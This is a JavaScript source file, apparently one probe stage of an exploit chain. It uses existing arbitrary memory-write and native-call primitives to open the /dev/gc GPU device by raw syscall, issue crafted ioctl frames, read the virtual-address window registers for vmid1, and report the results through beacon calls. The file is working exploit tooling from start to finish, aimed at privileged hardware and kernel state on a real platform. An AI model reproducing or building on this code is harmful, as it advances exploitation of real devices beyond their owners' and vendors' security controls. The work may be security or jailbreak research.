// probe492 — read vmid1's VA window registers: 0x290d (start lo), 0x292d (end lo).
// If both are 0, the PT base alone cannot map the IB and the window must be set.
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1, ws = -1, we = -1;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg); write32(F + 0x14, 0); write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 7;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) { copyreg(0x290d); return [FR('s'), CL('xs'), ER]; }
  if (R === 2) return [RD('rs'), ER];
  if (R === 3) { copyreg(0x292d); return [FR('e'), CL('xe'), ER]; }
  if (R === 4) return [RD('re'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P492O', `fd=${fd}`); return false; }
  if (R === 2) { ws = oracle(); beacon('P492S', `start=0x${ws.toString(16)}`); return false; }
  if (R === 4) { we = oracle(); beacon('P492E', `end=0x${we.toString(16)}`); return false; }
  if (R === 5) { beacon('P492', `start=0x${ws.toString(16)}|end=0x${we.toString(16)}|zero=${ws === 0 && we === 0 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
